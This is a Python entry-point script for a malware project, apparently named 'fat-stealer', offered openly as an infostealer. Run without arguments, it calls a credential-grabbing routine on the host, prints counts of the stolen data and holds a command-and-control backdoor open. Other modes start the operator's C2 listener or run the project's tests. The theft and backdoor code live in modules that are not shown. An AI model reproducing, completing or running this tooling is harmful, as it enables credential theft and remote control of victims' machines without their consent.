"""Unified entry point for fat-stealer.

    python main.py          Run the full steal on this machine, then
                            hold the C2 backdoor open.
    python main.py server   Run the C2 listener (operator machine).
    python main.py test     Run the test suite.

Every behavior is configured through config.json; see the README.
"""

from __future__ import annotations

import logging
import subprocess
import sys
from pathlib import Path

BANNER = r"""
    ______      __       _____ __             __
   / ____/___ _/ /_     / ___// /____  ____ _/ /__  _____
  / /_  / __ `/ __/_____\__ \/ __/ _ \/ __ `/ / _ \/ ___/
 / __/ / /_/ / /_/_____/__/ / /_/  __/ /_/ / /  __/ /
/_/    \__,_/\__/     /____/\__/\___/\__,_/_/\___/_/

                [@] Coded by JetBerri
"""

USAGE = """Usage:
  python main.py          Run the full steal, then hold the C2 backdoor open
  python main.py server   Start the C2 listener (operator machine)
  python main.py test     Run the test suite
"""


def run_steal() -> None:
    """Run the full pipeline and then hold the C2 session open."""
    import malware

    results = malware.grab_credentials()

    print("\n=== fat-stealer summary ===")
    for name, count in results["counts"].items():
        print(f"  {name}: {count}")

    print("\nHolding the C2 backdoor open. Press Ctrl+C to stop.")
    malware.backdoor_client()


def run_server() -> None:
    """Start the C2 listener."""
    server_script = Path(__file__).resolve().parent / "server.py"
    subprocess.run([sys.executable, str(server_script)])


def run_tests() -> int:
    """Run the test suite with the current interpreter."""
    test_script = Path(__file__).resolve().parent / "tests" / "test_malware.py"
    return subprocess.call([sys.executable, str(test_script)])


def main(argv: list[str]) -> int:
    """Dispatch the requested command."""
    if not argv:
        logging.basicConfig(
            level=logging.INFO,
            format="%(asctime)s [%(levelname)s] %(message)s",
        )
        print(BANNER)
        run_steal()
        return 0

    command = argv[0].lower()
    if command == "server":
        run_server()
        return 0
    if command == "test":
        return run_tests()

    print(USAGE)
    return 1


if __name__ == "__main__":
    raise SystemExit(main(sys.argv[1:]))